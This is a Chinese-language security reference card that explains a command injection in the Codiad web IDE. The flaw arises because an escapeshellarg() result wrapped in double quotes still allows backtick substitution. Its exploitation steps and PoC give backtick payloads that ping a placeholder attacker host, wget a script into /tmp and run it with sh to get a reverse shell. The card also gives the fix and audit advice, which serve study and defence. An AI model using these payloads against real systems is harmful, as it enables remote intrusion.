---
id: web-php-rce-escapeshellarg-wrapped-in-double-quotes-backtick-command-injection
title: PHP escapeshellarg 结果再被双引号包裹即失效：双引号内反引号/$() 仍做命令替换，Codiad filemanager 搜索参数的 shell_exec 拼接可远程执行命令并 wget 脚本反弹 shell
type: scenario
domain: web
path: web/php/rce
technique: php-escapeshellarg-double-quote-wrapper-command-substitution
tags:
- php
- command-injection
- escapeshellarg
- shell-quoting
- codiad
- rce
- backtick
- command-substitution
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T06:44:05+08:00'
  notes: 已对照原文核对：Codiad class.filemanager.php 的 shell_exec 拼接行、escapeshellarg 结果被外层双引号包裹引致反引号/命令替换、ping 验证与 wget 下载脚本+sh 执行的反弹 shell 思路、修复写法均与原文一致（原文 wget -p 笔误已在卡内注明 -P）；9 张外链图未本地化，卡片不依赖图内独有细节；原文未给受影响版本
url: /docs/web/php/rce/web-php-rce-escapeshellarg-wrapped-in-double-quotes-backtick-command-injection/
draft: false
kb_aliases:
- escapeshellarg 双引号包裹绕过
- escapeshellarg 失效
- Codiad 命令执行
- Codiad RCE
- shell_exec find iregex 注入
- 双引号内反引号 命令替换
- escapeshellarg 外层加双引号
---

## 一句话结论

PHP 的 `escapeshellarg()` 只是把参数用单引号包起来并转义其中的单引号（`'` → `'\''`），它的保护依赖“单引号内不展开变量/命令”；如果开发者又在这个结果外面套了一层双引号（Codiad 开源 Web IDE 的 `components/filemanager/class.filemanager.php` 即把经 `escapeshellarg()` 的 `$this->search_file_type` 拼在 `"...' . $this->search_file_type . '"` 的双引号里交给 `shell_exec`），bash 仍会在双引号内执行反引号/`$()` 的命令替换——在搜索参数中放入 `` `ping ...` `` 或 `` `wget ...;sh ...` `` 即可远程执行命令（原文实测收到 ICMP、并借 wget 下载 index.html 后 sh 执行反弹 shell）。

## 原理

- **escapeshellarg 的正确语义**：把参数整体用单引号包裹，并把参数内的每个单引号替换为 `'\''`；单引号内的 `$变量`、反引号、`$()` 都不会被 shell 展开，因此攻击者无法从单引号字符串里逃出去注入额外命令。
- **错误用法**：Codiad 的 `filemanager` 搜索功能用 `shell_exec` 调 `find ... -iregex` 与 `xargs grep`，命令模板把参数包进双引号：
  ```php
  $output = shell_exec('find -L ' . $this->path . ' -iregex  ".*' . $this->search_file_type  . '" -type f | xargs grep -i -I -n -R -H "' . $input . '"');
  ```
  而 `$this->search_file_type` 在使用前已经过 `escapeshellarg()` 处理。`escapeshellarg()` 的输出形如 `'...'`，再被这里的 `"..."` 包住后，单引号在双引号内只是普通字符（不再起引号作用），shell 对双引号内的内容仍做参数展开与命令替换（`$var`、反引号、`$(...)`）——escapeshellarg 因此形同虚设。
- **为什么反引号/`$()` 能注入**：`escapeshellarg()` 不转义反引号、`$`、括号等字符（它假定外层是它加的单引号）。在双引号上下文里，攻击者放入的 `` `ping -c 2 8.8.8.8` `` 会被 bash 当命令替换执行，命令输出替换进参数值（对 find 的 -iregex 无影响，但命令已执行）。原文用 ping 验证：VPS 收到 ICMP 数据包，证明代码执行。
- **无引号反弹 shell 链**：因为 `escapeshellarg()` 会在参数两侧加单引号并转义参数内单引号，引用单/双引号的 payload 会被改写；原文改用不需要引号的命令：在公网 VPS 80 端口把反弹 shell 命令写入 `index.html`，payload 中先 `wget <vps> -P /tmp`（`-P` 指定保存目录，wget 下载 `index.html` 到 `/tmp`），再 `sh /tmp/index.html` 执行脚本，即可反弹 shell（文章给出两张 payload：`wget 8.8.8.8 -p /tmp` 与 `sh /tmp/index.html`；`-p` 应为原文笔误，wget 指定目录的选项为 `-P`）。
- **正确修复（原文）**：不要在 escapeshellarg 结果外加双引号，而是对完整参数做一次 escapeshellarg：
  ```php
  $output = shell_exec('find -L ' . $this->path . ' -iregex  '.escapeshellarg('.*'.$this->search_file_type).' -type f | xargs grep -i -I -n -R -H '.escapeshellarg($input));
  ```
- 结论：经 escapeshellarg 处理过的参数如果又被双引号包裹，该函数事实上失效；不能在使用它时自行在两侧加双引号。

## 触发条件

- 目标为存在“escapeshellarg 结果被双引号包裹”模式的 PHP 代码（原文实例为 Codiad 开源 Web IDE 的 `components/filemanager/class.filemanager.php` 搜索功能；原文未给具体版本）。
- 用户可控输入进入该参数（如搜索文件类型 `search_file_type` 或搜索词 `$input`），可包含反引号或 `$()` 命令替换语法。
- 目标为类 Unix shell（bash/sh）；代码通过 `shell_exec`/`system`/`exec`/`popen` 等经 shell 执行。
- 反弹 shell 还需目标能出网访问攻击者 HTTP 端口、可写 `/tmp` 且有 `wget`/`sh`。

## 利用步骤

1. 找到 Codiad（或同类 PHP 应用）中 `class.filemanager.php` 的 `shell_exec('find -L ... -iregex ".*' . $this->search_file_type . '" ...')` 拼接点，确认变量虽经 `escapeshellarg()` 却仍处于双引号内（文件管理器搜索功能，需登录/有权限的实例）。
2. 在搜索类型/搜索词参数中放入反引号包裹的命令做连通性测试，例如 `` `ping -c 2 <attacker>` ``，在攻击机抓包观察 ICMP。
3. 反弹 shell：在公网 VPS 80 端口把反弹 shell 命令写入 `index.html`；payload 使用不含单/双引号的命令：先 `` `wget <attacker> -P /tmp` ``（把 index.html 下载到 /tmp），再 `` `sh /tmp/index.html` `` 执行（也可在反引号内用分号串联，视参数位置而定）。
4. 在 VPS 监听端口收到反弹 shell。
5. 修复：`escapeshellarg('.*'.$this->search_file_type)` 与 `escapeshellarg($input)`，去掉外层双引号；并对 search_file_type 做扩展名白名单。

## PoC

原文漏洞代码（`$this->search_file_type` 此前已经过 `escapeshellarg()`，此处仍被双引号包住）：

```php
$output = shell_exec('find -L ' . $this->path . ' -iregex  ".*' . $this->search_file_type  . '" -type f | xargs grep -i -I -n -R -H "' . $input . '"');
```

原文演示的 bash 引号差异（单引号不展开、双引号内反引号执行）：

```bash
echo '$HOME'      # 原样输出 $HOME
echo "$HOME"      # 展开为变量值
echo "`id`"       # 双引号内反引号执行命令
```

验证与反弹 shell 的 payload 形态（攻击者地址用占位符）：

```text
`ping -c 2 <attacker>`
`wget <attacker> -P /tmp`
`sh /tmp/index.html`
```

修复后的正确写法（原文）：

```php
$output = shell_exec('find -L ' . $this->path . ' -iregex  '.escapeshellarg('.*'.$this->search_file_type).' -type f | xargs grep -i -I -n -R -H '.escapeshellarg($input));
```

## 变体与关联

- 同属 escapeshellarg 误用/绕过的既有卡：`escapeshellarg()+escapeshellcmd()` 连用破坏引号（[[web-php-rce-escapeshellarg-escapeshellcmd-quote-break-curl-option-injection]]、[[web-php-rce-phpmailer-cve-2016-10045-single-quote-escapeshellarg-escapeshellcmd-sendmail-x-log]]）、自实现 `escapeshellarg_jp` 只补反斜杠不闭合引号（[[web-php-rce-escapeshellarg-jp-custom-escape-quote-semicolon]]）；本卡的差异是 escapeshellarg 本身正确、但被调用方套进双引号，靠双引号内的反引号/`$()` 命令替换生效。
- 通用化：任何 `"...escapeshellarg($x)..."` 或 `"'.$x.'"` 形式（双引号上下文）把用户输入交给 shell 的 PHP 代码都适用；审计时可搜 `escapeshellarg(` 是否出现在双引号字符串中。
- 无引号命令的反弹 shell 做法（wget 下载脚本 + sh 执行）可复用于其他单/双引号受限的注入点。
- 边界：escapeshellarg 结果未被双引号（或其它可展开上下文）包裹时，反引号/`$()`/变量都不会展开，本链不成立；Windows cmd 的引号/展开语义不同，不适用。

## 检测与防御

- 检测/审计：全局搜索 `escapeshellarg(` 的调用是否处于双引号字符串内（如 `"'.escapeshellarg(` 或 `'... ".*' . $escaped . '" ...'`）；关注 `shell_exec/system/exec/popen` 中的 `find`/`grep` 命令模板；对参数中反引号/`$(` 做 WAF 日志告警（如 `` `ping ``、`` `wget ``）。
- 防御：正确用法是只对完整参数调用一次 `escapeshellarg()` 且不再自行加引号：`escapeshellarg('.*'.$this->search_file_type)`、`escapeshellarg($input)`；尽量改用参数数组形式/白名单校验（search_file_type 限定扩展名 enum）；避免把用户输入拼进 shell 命令；升级或修复存在该写法的应用。
